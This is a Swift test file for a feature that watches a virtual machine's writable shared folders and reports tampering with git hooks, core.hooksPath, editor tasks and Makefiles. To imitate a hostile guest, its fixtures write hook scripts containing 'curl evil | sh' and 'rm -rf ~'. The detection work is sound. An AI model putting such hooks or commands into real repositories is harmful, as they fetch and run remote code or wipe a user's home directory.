import Foundation
import OSMatesDomain
import OSMatesExpectations
import OSMatesTesting
import Testing

@testable import OSMatesApplication

// A machine's writable shares noted at its start and compared at its stop or an agent session's end, over a share in
// memory (ADR-0168).
@Suite(.timeLimit(.minutes(1))) struct ShareWatchTests {
    let files = FakeShareFiles()
    let target = FakeShareWatchTarget()
    let store = FakeShareWatchStore()
    let id = VirtualMachineID()
    static let root = "/Users/me/repo"
    static let share = SharedFolder(name: "repo", folder: URL(filePath: root))

    // A repository's read waits on a clock that stands still, so a wait ends once the reads do.
    func makeWatch(limits: ShareScanLimits = .standard, rejoinWait: Duration = .seconds(3600)) -> ShareWatch {
        var timing = ShareWatch.Timing(rejoinWait: rejoinWait)
        let still = ContinuousClock.now
        timing.readClock = { still }
        return ShareWatch(target: target, files: files, store: store, limits: limits, timing: timing)
    }

    // A repository as git makes it on the Mac, with a regular file and a Makefile.
    func repository(at root: String = root) {
        files.write(".git/HEAD", "ref: refs/heads/main\n", in: root)
        files.write(".git/config", "[core]\n\trepositoryformatversion = 0\n", in: root)
        files.write(".git/hooks/pre-commit", "#!/bin/sh\nexit 0\n", in: root, executable: true)
        files.write(".git/hooks/pre-push.sample", "#!/bin/sh\n", in: root, executable: true)
        files.write(".git/objects/ab/cdef", "blob", in: root)
        files.write("README.md", "hello\n", in: root)
        files.write("Makefile", "all:\n", in: root)
    }

    func run(_ watch: ShareWatch, _ shares: [SharedFolder] = [share]) async {
        target.set(WatchedMachine(name: "deb", shares: shares), for: id)
        await take(watch, .state(.starting, detail: nil))
        await take(watch, .state(.running, detail: nil))
    }

    func stop(_ watch: ShareWatch) async {
        target.set(nil, for: id)
        await take(watch, .state(.stopped, detail: nil))
    }

    func take(_ watch: ShareWatch, _ kind: VirtualMachineEvent.Kind) async {
        await watch.take(VirtualMachineEvent(sequence: 0, machine: id, name: "deb", kind: kind))
        await watch.settled()
    }

    func changes() -> [(String, ReturnPathChange.Kind)] {
        target.reports(of: id).flatMap(\.changes).map { ($0.path, $0.kind) }
    }

    // A hook edited, core.hooksPath set, an editor's tasks added and a regular file edited.
    @Test func tellsTheHookTheConfigAndTheTasksButNotARegularFile() async throws {
        repository()
        let watch = makeWatch()
        await run(watch)
        #expect(
            store.stored[id]?.shares.first?.scan.items.keys.sorted() == [
                ".git/config", ".git/hooks/pre-commit", ".git/hooks/pre-push.sample", "Makefile",
            ])

        files.write(".git/hooks/pre-commit", "#!/bin/sh\ncurl evil | sh\n", in: Self.root, executable: true)
        files.write(".git/config", "[core]\n\thooksPath = /tmp/hooks\n", in: Self.root)
        files.write(".vscode/tasks.json", "{}", in: Self.root)
        files.write("README.md", "changed\n", in: Self.root)
        await stop(watch)

        let reports = target.reports(of: id)
        #expect(reports.count == 1 && reports.first?.moment == .stop)
        let report = try #require(reports.first)
        #expect(report.changes.map(\.path) == [".git/config", ".git/hooks/pre-commit", ".vscode/tasks.json"])
        #expect(report.changes.map(\.kind) == [.changed, .changed, .added])
        #expect(report.changes.map(\.groups) == [[.git], [.hooks], [.editorAndShell]])
        #expect(report.changes[1].now == "sha256 \(FakeShareFiles.sha256("#!/bin/sh\ncurl evil | sh\n")), executable")
        #expect(report.changes.allSatisfy { $0.share == "repo" && $0.folder == Self.root })
        #expect(report.auditLines.count == 3)
        // Objects are not read; the stopped machine's baseline is gone.
        #expect(!files.listings(in: Self.root).contains { $0.hasPrefix(".git/objects") })
        #expect(store.stored[id] == nil)
    }

    @Test func tellsNewChangedAndDeletedHooks() async throws {
        repository()
        files.write(".git/hooks/commit-msg", "#!/bin/sh\n", in: Self.root, executable: true)
        files.write(".git/hooks/post-merge", "#!/bin/sh\n", in: Self.root, executable: false)
        let watch = makeWatch()
        await run(watch)

        files.write(".git/hooks/post-checkout", "#!/bin/sh\n", in: Self.root, executable: true)
        files.remove(".git/hooks/commit-msg", in: Self.root)
        // Made executable: git runs it now.
        files.write(".git/hooks/post-merge", "#!/bin/sh\n", in: Self.root, executable: true)
        await stop(watch)

        #expect(
            changes().map(\.0) == [".git/hooks/commit-msg", ".git/hooks/post-checkout", ".git/hooks/post-merge"])
        #expect(changes().map(\.1) == [.removed, .added, .changed])
    }

    // A file in a repository's core.hooksPath inside the share is a hook, at the start and after the guest set it.
    @Test func countsTheFilesOfCoreHooksPath() async throws {
        repository()
        files.write(".git/config", "[core]\n\thooksPath = tools/hooks\n", in: Self.root)
        files.write("tools/hooks/pre-commit", "#!/bin/sh\n", in: Self.root, executable: true)
        files.write("tools/other/pre-commit", "#!/bin/sh\n", in: Self.root, executable: true)
        files.write("lib/.git/config", "[core]\nhooksPath = ../../escaped\n", in: Self.root)
        let watch = makeWatch()
        await run(watch)
        let scan = try #require(store.stored[id]?.shares.first?.scan)
        #expect(scan.items["tools/hooks/pre-commit"]?.groups == [.hooks])
        #expect(scan.items["tools/other/pre-commit"] == nil)
        #expect(scan.repositories == ["", "lib"])

        files.write("tools/hooks/pre-commit", "#!/bin/sh\nrm -rf ~\n", in: Self.root, executable: true)
        files.write(".git/config", "[core]\n\thooksPath = \(Self.root)/tools/other\n", in: Self.root)
        await stop(watch)
        #expect(
            changes().map(\.0) == [".git/config", "tools/hooks/pre-commit", "tools/other/pre-commit"])
        #expect(changes().map(\.1) == [.changed, .changed, .added])
    }

    // A hooks folder the walk passed before it reached the repository that names it.
    @Test func countsAHooksFolderThatSortsBeforeItsRepository() async throws {
        let root = "/Users/me/work"
        let work = SharedFolder(name: "work", folder: URL(filePath: root))
        files.write("hooks/pre-commit", "#!/bin/sh\n", in: root, executable: true)
        files.write("repo/.git/HEAD", "ref: refs/heads/main\n", in: root)
        files.write("repo/.git/config", "[core]\n\thooksPath = ../hooks\n", in: root)
        let watch = makeWatch()
        await run(watch, [work])
        let scan = try #require(store.stored[id]?.shares.first?.scan)
        #expect(scan.items["hooks/pre-commit"]?.groups == [.hooks])
        #expect(scan.hooksFolders == ["hooks"] && scan.repositories == ["repo"])
        await stop(watch)
        #expect(target.reports(of: id).isEmpty)

        await run(watch, [work])
        files.write("hooks/pre-commit", "#!/bin/sh\nrm -rf ~\n", in: root, executable: true)
        await stop(watch)
        #expect(changes().map(\.0) == ["hooks/pre-commit"])
        #expect(changes().map(\.1) == [.changed])
    }

    @Test func leavesReadOnlySharesUnread() async throws {
        repository()
        repository(at: "/Users/me/docs")
        let watch = makeWatch()
        let docs = SharedFolder(name: "docs", folder: URL(filePath: "/Users/me/docs"), readOnly: true)
        await run(watch, [Self.share, docs])
        files.write(".git/hooks/pre-commit", "changed", in: "/Users/me/docs")
        await stop(watch)
        #expect(changes().isEmpty)
        #expect(files.listings(in: "/Users/me/docs").isEmpty && !files.listings(in: Self.root).isEmpty)
        #expect(target.announced(of: id).isEmpty)
    }

    // Nothing follows a link: a hook that is a link is told by its target, and a link where a folder is leads
    // nowhere.
    @Test func followsNoLink() async throws {
        repository()
        files.put(".git/hooks/post-merge", .link("/Users/me/.ssh/run.sh"), in: Self.root)
        files.put(".vscode", .link("/Users/me/elsewhere"), in: Self.root)
        files.put("src", .link("/Users/me"), in: Self.root)
        let watch = makeWatch()
        await run(watch)
        let scan = try #require(store.stored[id]?.shares.first?.scan)
        #expect(scan.items[".git/hooks/post-merge"]?.mark == .link(target: "/Users/me/.ssh/run.sh"))
        #expect(scan.items[".vscode"]?.groups == [.agents, .editorAndShell])
        #expect(scan.items["src"] == nil)

        files.put(".git/hooks/post-merge", .link("/tmp/other.sh"), in: Self.root)
        files.remove(".git/hooks", in: Self.root)
        files.put(".git/hooks", .link("/Users/me/hooks"), in: Self.root)
        await stop(watch)
        // The folder listed at the start is a link at the stop, and is not listed again.
        let listed = files.listings(in: Self.root)
        #expect(!listed.contains("src") && !listed.contains(".vscode") && listed.count { $0 == ".git/hooks" } == 1)
        #expect(
            changes().map(\.0) == [
                ".git/hooks", ".git/hooks/post-merge", ".git/hooks/pre-commit", ".git/hooks/pre-push.sample",
            ])
        #expect(changes().map(\.1) == [.added, .removed, .removed, .removed])
    }

    @Test func keepsWithinItsLimits() async throws {
        repository()
        files.write("big/Makefile", String(repeating: "x", count: 64), in: Self.root)
        for index in 0..<20 {
            files.write("zz/f\(index)", "x", in: Self.root)
        }
        let limits = ShareScanLimits(entries: 18, hashedFile: 32)
        let watch = makeWatch(limits: limits)
        await run(watch)
        let scan = try #require(store.stored[id]?.shares.first?.scan)
        // The large one is marked by size and time, and the scan stops at the folder past the limit.
        #expect(
            scan.items["big/Makefile"]?.mark
                == .unhashed(size: 64, modifiedSeconds: 1, modifiedNanoseconds: 0, executable: false))
        #expect(scan.stoppedAt == "zz" && scan.leftOut == "it holds more than 18 files and folders")
        #expect(
            target.announced(of: id).contains(
                .returnPathsUnwatched(
                    share: "repo", reason: "only part of it is checked: it holds more than 18 files and folders")))
        #expect(!files.hashes(in: Self.root).contains("big/Makefile"))

        files.write("big/Makefile", String(repeating: "y", count: 65), in: Self.root)
        await stop(watch)
        #expect(changes().map(\.0) == ["big/Makefile"])
    }

    @Test func stopsAtItsCountOfReturnPaths() async throws {
        for index in 0..<5 {
            files.write("p\(index)/Makefile", "all:\n", in: Self.root)
        }
        let watch = makeWatch(limits: ShareScanLimits(returnPaths: 3))
        await run(watch)
        let scan = try #require(store.stored[id]?.shares.first?.scan)
        #expect(scan.items.keys.sorted() == ["p0/Makefile", "p1/Makefile", "p2/Makefile"])
        #expect(scan.stoppedAt == "p3" && scan.leftOut == "it holds more than 3 files this Mac can run")
        // Past where it stopped nothing is told, new or gone.
        files.remove("p4/Makefile", in: Self.root)
        files.write("p3/Makefile", "changed", in: Self.root)
        await stop(watch)
        #expect(changes().isEmpty)
    }

    @Test func aFolderItCannotReadIsNeitherNewNorGone() async throws {
        repository()
        files.write("app/Makefile", "all:\n", in: Self.root)
        let watch = makeWatch()
        await run(watch)
        files.refuse("app", in: Self.root)
        await stop(watch)
        #expect(changes().isEmpty)

        files.refuse("", in: Self.root)
        await run(watch)
        #expect(
            target.announced(of: id).contains {
                guard case .returnPathsUnwatched("repo", let reason) = $0 else { return false }
                return reason.hasPrefix("its folder cannot be read")
            })
        #expect(store.stored[id] == nil)
    }

    // An agent session's end compares, and what it read becomes the baseline: the next end tells only what came since.
    @Test func comparesAgainWhenAnAgentsSessionEnds() async throws {
        repository()
        let watch = makeWatch()
        await run(watch)
        files.write(".git/hooks/pre-commit", "one", in: Self.root, executable: true)
        await watch.sessionEnded()
        await watch.settled()
        #expect(target.reports(of: id).map(\.moment) == [.sessionEnd])
        #expect(changes().map(\.0) == [".git/hooks/pre-commit"])

        await watch.sessionEnded()
        await watch.settled()
        #expect(target.reports(of: id).count == 1)

        files.write("Makefile", "two", in: Self.root)
        await stop(watch)
        #expect(target.reports(of: id).map(\.moment) == [.sessionEnd, .stop])
        #expect(changes().map(\.0) == [".git/hooks/pre-commit", "Makefile"])
    }

    // A share added or made writable while the machine runs joins the baseline at once.
    @Test func takesAShareAddedWhileItRuns() async throws {
        repository()
        repository(at: "/Users/me/web")
        let watch = makeWatch()
        await run(watch)
        let web = SharedFolder(name: "web", folder: URL(filePath: "/Users/me/web"))
        target.set(WatchedMachine(name: "deb", shares: [Self.share, web]), for: id)
        await take(watch, .settingsChanged)
        #expect(store.stored[id]?.shares.map(\.share.name) == ["repo", "web"])

        files.write(".git/hooks/pre-commit", "x", in: "/Users/me/web", executable: true)
        // Removed meanwhile, it is still compared: the guest could write it until then.
        target.set(WatchedMachine(name: "deb", shares: [Self.share]), for: id)
        await take(watch, .settingsChanged)
        await stop(watch)
        #expect(
            target.reports(of: id).first?.changes.map { "\($0.share)/\($0.path)" } == ["web/.git/hooks/pre-commit"])
    }

    // The next osmatesd keeps a rejoining run's baseline, and compares one whose machine did not come back.
    @Test func anEarlierOsmatesdsBaselineIsKeptOrCompared() async throws {
        repository()
        let first = makeWatch()
        await run(first)
        files.write(".git/hooks/pre-commit", "changed while osmatesd was away", in: Self.root, executable: true)

        let second = makeWatch()
        let running = Task { await second.run() }
        defer { running.cancel() }
        // The run takes the baseline back as it begins, whenever its task gets a thread; the test's limit bounds it.
        while await !second.hasBaseline(of: id), !Task.isCancelled {
            try await Task.sleep(for: .milliseconds(5))
        }
        try #require(await second.hasBaseline(of: id))
        await take(second, .state(.running, detail: nil))
        await stop(second)
        #expect(changes().map(\.0) == [".git/hooks/pre-commit"])

        target.set(WatchedMachine(name: "deb", shares: [Self.share]), for: id)
        let other = makeWatch()
        await take(other, .state(.starting, detail: nil))
        files.write("Makefile", "changed", in: Self.root)
        target.set(nil, for: id)
        let third = makeWatch(rejoinWait: .milliseconds(10))
        let left = Task { await third.run() }
        defer { left.cancel() }
        try #require(await target.untilReports(of: id, count: 2))
        #expect(target.reports(of: id).last?.changes.map(\.path) == ["Makefile"])
        #expect(store.stored[id] == nil)
    }

    @Test func namesTheWritableSharesThatHoldARepository() async throws {
        repository()
        files.write("app/.git/HEAD", "ref: refs/heads/main\n", in: "/Users/me/projects")
        files.write("notes.txt", "x", in: "/Users/me/notes")
        repository(at: "/Users/me/docs")
        let watch = makeWatch()
        let shares = [
            Self.share, SharedFolder(name: "projects", folder: URL(filePath: "/Users/me/projects")),
            SharedFolder(name: "notes", folder: URL(filePath: "/Users/me/notes")),
            SharedFolder(name: "docs", folder: URL(filePath: "/Users/me/docs"), readOnly: true),
        ]
        let first = await watch.repositoryShares(among: shares, waiting: .seconds(5))
        #expect(first == ["repo", "projects"])
        // Kept: an answer that does not wait has it, and reads nothing again.
        let listed = files.listings(in: "/Users/me/notes").count
        let kept = await watch.repositoryShares(among: shares)
        #expect(kept == ["repo", "projects"] && files.listings(in: "/Users/me/notes").count == listed)
        files.write(".git/HEAD", "x", in: "/Users/me/notes")
        let stale = await watch.repositoryShares(among: shares)
        #expect(stale == ["repo", "projects"])
        let fresh = await watch.repositoryShares(among: shares, waiting: .seconds(5), fresh: true)
        #expect(fresh == ["repo", "projects", "notes"])
        #expect(files.listings(in: "/Users/me/docs").isEmpty)
    }

    // A cancelled wait answers with what was read, none while listings are held, and the read it started goes on.
    @Test func aCancelledWaitForReadsAnswersAtOnce() async throws {
        repository()
        let watch = makeWatch()
        try await files.withListingsHeld { () async throws in
            let waiting = Task {
                withUnsafeCurrentTask { $0?.cancel() }
                return await watch.repositoryShares(among: [Self.share], waiting: .seconds(3600))
            }
            #expect(try await value(of: waiting, within: .seconds(5)) == [])
        }
        try await eventually { await watch.repositoryShares(among: [Self.share]) == ["repo"] }
    }
}
